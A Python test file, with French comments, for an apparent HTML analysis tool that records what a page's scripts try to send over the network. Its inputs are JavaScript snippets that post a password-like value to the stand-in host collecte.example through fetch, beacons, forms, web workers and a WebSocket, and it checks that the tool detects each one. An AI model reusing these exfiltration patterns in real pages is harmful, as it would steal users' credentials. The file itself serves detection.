# SPDX-FileCopyrightText: 2026 GuatX
# SPDX-License-Identifier: AGPL-3.0-or-later
"""HTML soumis : ce que ses scripts tentent d'envoyer est relevé, ou dit illisible. Sans réseau, rien
ne part, mais la requête dit déjà où et quoi."""
from __future__ import annotations

import pytest

render = pytest.importorskip("runner_analysis.render")
pytestmark = pytest.mark.integration

_TO = "https://collecte.example/x"


def _judge(script: str):
    return render.render_html(f"<!doctype html><p>Une page ordinaire, avec assez de mots.</p><script>{script}</script>", "job")[0]


def _send(body: str, more: str = "") -> str:
    return f"fetch('{_TO}', {{method: 'POST', {body and 'body: ' + body + ','} {more}}}).catch(() => 0);"


def _shared(code: str) -> str:
    """D'un fichier, Chromium n'en lance un que depuis une adresse `data:`."""
    return f"new SharedWorker('data:text/javascript,' + encodeURIComponent(`{code}`))"


def _posts(result) -> list[tuple[str, str | None, bool]]:
    return [(n.url, n.post_data, n.truncated("post_data")) for n in result.network if n.method == "POST"]


@pytest.mark.parametrize("script, body", [
    (_send("'mdp=abc'"), "mdp=abc"),
    (_send("new Blob(['mdp=', 'abc'])"), "mdp=abc"),
    (f"navigator.sendBeacon('{_TO}', new Blob(['mdp=abc']))", "mdp=abc"),
    (f"navigator.sendBeacon('{_TO}')", None),
    (_send("new Blob([])"), None),
    (f"new Worker(URL.createObjectURL(new Blob([`{_send('new Blob([1, 2])')}`])))", "12"),
    (_shared(_send("new Blob([1, 2])")), "12"),
    (_shared(_send("'mdp=abc'") + "close()"), "mdp=abc"),
], ids=["texte", "fichier", "signal", "signal vide", "fichier vide", "worker", "SharedWorker", "SharedWorker qui se ferme"])
def test_what_a_script_sends_is_read(script, body):
    result = _judge(script)
    assert _posts(result) == [(_TO, body, False)] and result.verdict == "benign"


def test_a_form_is_read_with_its_file():
    ((_, body, unread),) = _posts(_judge(
        f"const f = new FormData(); f.append('mot', 'abc'); f.append('f', new File(['contenu'], 'x.txt')); {_send('f')}"))
    assert body.index("abc") < body.index("contenu") and not unread


def test_a_form_the_page_submits_itself_is_read():
    ((_, body, unread),) = _posts(_judge(f"""document.body.innerHTML = '<form method=post action="{_TO}"><input name=mot value=abc></form>';
document.forms[0].submit()"""))
    assert body == "mot=abc" and not unread


def test_the_websocket_of_a_shared_worker_is_listed():
    result = _judge(_shared("new WebSocket('wss://collecte.example/ws')"))
    assert ("wss://collecte.example/ws", "websocket") in {(n.url, n.resource_type) for n in result.network}


@pytest.mark.parametrize("script", [
    _send("new ReadableStream({start(c) { c.enqueue(new Uint8Array([65])); c.close(); }})", "duplex: 'half'"),
    _send(""),
], ids=["flux", "sans contenu"])
def test_what_may_be_a_stream_is_not_taken_for_empty(script):
    """Sans réseau, rien ne les distingue."""
    result = _judge(script)
    assert _posts(result) == [(_TO, None, True)] and result.verdict == "unknown"
